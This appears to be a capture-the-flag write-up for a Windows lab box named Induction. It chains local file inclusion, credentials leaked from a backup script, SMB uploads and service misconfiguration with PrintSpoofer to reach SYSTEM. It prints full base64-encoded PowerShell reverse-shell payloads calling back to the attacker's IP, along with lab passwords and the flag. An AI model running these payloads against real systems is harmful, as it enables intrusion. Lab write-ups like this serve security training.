# Lab Report - Induction


# Overview 
---
- **Difficulty**: Medium
- **Platform**: Windows
- **Link**: https://www.hacksmarter.org/courses/34b90e36-a551-4916-924f-03344633bf84

## Resolution Summary 
---
On the web application on port 80, a file inclusion vulnerability allowed us to include the `backup.ps1` file, which held admin credentials for the web application. After recovering the admin's credentials, we could run PS scripts. Furthermore, having gained write access over the SMB share `fyodor_documents_backup`, we uploaded a malicious PS script then ran it from the web application, allowing us to achieve a foothold. Afterwards, we abused weak permissions over a service to gain a shell as `NT Network Services`. Finally, we gained a SYSTEM shell by abusing `SeImpersonatePrivilege` via `GodPotato`.

# Information Gathering 
---
- First off, we ran an Nmap scan and discovered a web application running on port 80, as well as an SMB server on port 445: 
```bash
sudo nmap 10.1.171.97 -p- -vv
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- The web application on port 80 was a script management application. While the `Run Script` feature was locked behind a login portal, we could inspect logs under the `Logs` tab:
```bash
http://10.1.171.97/logs?file=app.log
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


# Exploitation
---
- The URL seemed to be including local files via the `file` GET parameter. Therefore, we tested for LFI and could include the `C:\Windows\win.ini` file, confirming the vulnerability: 
```bash
http://10.1.171.97/logs?file=C:\Windows\win.ini
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- We kept that in mind and moved on the the available SMB sever. We noticed that had read access as guest to the `fyodor_documents_backup` share: 
```bash
nxc smb 10.1.171.97 -u 'admin' -p '' --shares
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- After authenticating to the `fyodor_documents_backup` share, we discovered two files, which we downloaded to our attacking machine:
	- Note that the other (blurred) files were uploaded by us during the testing (they will become handy later)
```bash
smbclient //10.1.171.97/fyodor_documents_backup -U guest
ls
get backup.ps1
cd app
get app.py
exit
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- The `backup.ps1` file was performing a backup operation. More importantly, we noticed that it stored credentials.
	- These credentials were not valid, but we could recover the valid ones by finding the updated `backup.ps1` file.
```bash
cat backup.ps1
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Afterwards, we inspected the `app.py` file, which allowed us to confirm two things:
	- First, there is a placeholder for a secret key (the MD5 password was not crackable).
	- Next, there is a filter that "prevents" us from including `.py` files. However, it can be bypassed by using `.pY` instead.
	- Finally, the `Run Scripts` feature allows us to run arbitrary PS1 files, and get their console output.
```bash
cat app.py
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- Next, we headed back to the web application.

- Having in mind the filter mechanism for python files, we successfully included the `app.py` file and recovered the value of the secret key: 
```bash
http://10.1.171.97/logs?file=app.pY
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- Since the share name was `fyodor_documents_backup`, we safely assumed that its content was a backup of the files under `C:\Users\fyodor\Documents`. We confirmed that hypothesis by including the `backup.ps1` file, allowing us to recover credentials:
```bash
http://10.1.171.97/logs?file=C:\Users\fyodor\Documents\backup.ps1
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- Using our newly recovered pair of credentials `admin:HallacaDeCarneFTW123!`, we could gain an authenticated access to the web application and unlock the `Run Script` feature: 
```bash
http://10.1.171.97/login
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- We started by creatinga PS script that runs `whoami /all` for PoC purposes: 
```bash
echo 'whoami /all' > whoami.ps1
```

- From there, we noticed that we could run scripts in two different fashions: 
## Method 1
---
- We have found earlier a user `fyodor` and a secret key `CrimeAndPunishmentAxe33!`, which was the password of the `fyodor` user. We used these credentials and noticed that we now had write access to the `fyodor_documents_backup` share: 
```bash
nxc smb 10.1.171.97 -u 'fyodor' -p 'CrimeAndPunishmentAxe33!' --shares
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


- Therefore, we could upload a PS1 script on the share first: 
```bash
smbclient //10.1.171.97/fyodor_documents_backup -U fyodor
put whoami.ps1
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


- Then we executed via the web application: 
	- We could guess the path since it usually is `C:\[share name]\[file]`
```bash
http://10.1.171.97/run
```
<p align="center">
  <img src="./assets/Screenshots/15.png" />
</p>


## Method 2
---
- We could start an SMB server in order to serve our PS1 scripts: 
```bash
smbserver.py -smb2support share /tmp/test -debug
```

- Then we queried our PS1 script by using the UNC path:
```bash
http://10.1.171.97/run
```
<p align="center">
  <img src="./assets/Screenshots/16.png" />
</p>


- Note that this approach would allow us to retrieve the NTLMv2 hash of `fyodor`. However, it was not crackable.
<p align="center">
  <img src="./assets/Screenshots/17.png" />
</p>


- Either ways, having confirmed RCE, we set up a listener: 
```bash
penelope -p 80
```

- Then we ran a PS reverse shell and gained an a shell session on the target as `fyodor`: 
	- We could have used either of the methods above.
	- Here we used [this](https://github.com/samratashok/nishang/blob/master/Shells/Invoke-PowerShellTcp.ps1) reverse shell and added the `Invoke-PowerShellTcp -Reverse -IPAddress 10.200.112.241 -Port 80` line at the end so it auto executes too.
```bash
http://10.1.171.97/run
```
<p align="center">
  <img src="./assets/Screenshots/18.png" />
</p>


# Privilege Escalation
---
- We transferred the Privesccheck script over to the target and ran it in order to discover any privilege escalation path. We noticed that we had full control on a service `tapisrv` running as `NT AUTHORITY\NetworkService`: 
```bash
import-module .\PrivescCheck.ps1
Invoke-PrivescCheck -Report HTML
```
<p align="center">
  <img src="./assets/Screenshots/19.png" />
</p>


- Therefore, we exploited the vulnerable service to run a reverse shell.
- First, we set up another listener: 
```bash
penelope -p 445
```

- Then we executed the following sequence of commands, which allowed us to gain a new shell as `nt authority\network service`: 
	- Note that if we did not use `cmd /c` for the binpath, it would somehow not work
```powershell
cmd /c sc config tapisrv binpath="cmd /c powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMgAwADAALgAxADEAMgAuADIANAAxACIALAA0ADQANQApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA="
cmd /c sc start tapisrv
```
<p align="center">
  <img src="./assets/Screenshots/20.png" />
</p>


- Noticing that `SeImpersonatePrivilege` was enabled, we transferred the `PrintSpoofer` exploit and gained a SYSTEM shell: 
	- We tried to use `GodPotato` first but it failed.
- First we set up another listener:
```bash
penelope -p 139
```

- Then we executed the exploited and gained a SYSTEM shell: 
```powershell
C:\Users\Public\PrintSpoofer.exe -c "powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMgAwADAALgAxADEAMgAuADIANAAxACIALAAxADMAOQApADsAJABzAHQAcgBlAGEAbQAgAD0AIAAkAGMAbABpAGUAbgB0AC4ARwBlAHQAUwB0AHIAZQBhAG0AKAApADsAWwBiAHkAdABlAFsAXQBdACQAYgB5AHQAZQBzACAAPQAgADAALgAuADYANQA1ADMANQB8ACUAewAwAH0AOwB3AGgAaQBsAGUAKAAoACQAaQAgAD0AIAAkAHMAdAByAGUAYQBtAC4AUgBlAGEAZAAoACQAYgB5AHQAZQBzACwAIAAwACwAIAAkAGIAeQB0AGUAcwAuAEwAZQBuAGcAdABoACkAKQAgAC0AbgBlACAAMAApAHsAOwAkAGQAYQB0AGEAIAA9ACAAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAALQBUAHkAcABlAE4AYQBtAGUAIABTAHkAcwB0AGUAbQAuAFQAZQB4AHQALgBBAFMAQwBJAEkARQBuAGMAbwBkAGkAbgBnACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACwAMAAsACAAJABpACkAOwAkAHMAZQBuAGQAYgBhAGMAawAgAD0AIAAoAGkAZQB4ACAAJABkAGEAdABhACAAMgA+ACYAMQAgAHwAIABPAHUAdAAtAFMAdAByAGkAbgBnACAAKQA7ACQAcwBlAG4AZABiAGEAYwBrADIAIAA9ACAAJABzAGUAbgBkAGIAYQBjAGsAIAArACAAIgBQAFMAIAAiACAAKwAgACgAcAB3AGQAKQAuAFAAYQB0AGgAIAArACAAIgA+ACAAIgA7ACQAcwBlAG4AZABiAHkAdABlACAAPQAgACgAWwB0AGUAeAB0AC4AZQBuAGMAbwBkAGkAbgBnAF0AOgA6AEEAUwBDAEkASQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABzAGUAbgBkAGIAYQBjAGsAMgApADsAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAcwBlAG4AZABiAHkAdABlACwAMAAsACQAcwBlAG4AZABiAHkAdABlAC4ATABlAG4AZwB0AGgAKQA7ACQAcwB0AHIAZQBhAG0ALgBGAGwAdQBzAGgAKAApAH0AOwAkAGMAbABpAGUAbgB0AC4AQwBsAG8AcwBlACgAKQA="
```
<p align="center">
  <img src="./assets/Screenshots/21.png" />
</p>


- Finally, we collected the flag: 
```powershell
cat C:\Users\Administrator\Desktop\root.txt;whoami;ipconfig
```


# Trophy 
---
**Root.txt → `e205f85d91490b42ca1b6279d1bf41ba`**

# Lessons Learned
---
- In the `binpath` field, we had to specify `cmd /c` before our powershell payload, as otherwise we got an odd error message: 
```bash
error 1053 
the service did not respond to the start or control request in a timely fashion
```

- The `nt authority\network service` could not access files uploaded on the share. Therefore we moved our exploits/files under `C:\Users\Public`, which was accessible to the said user.
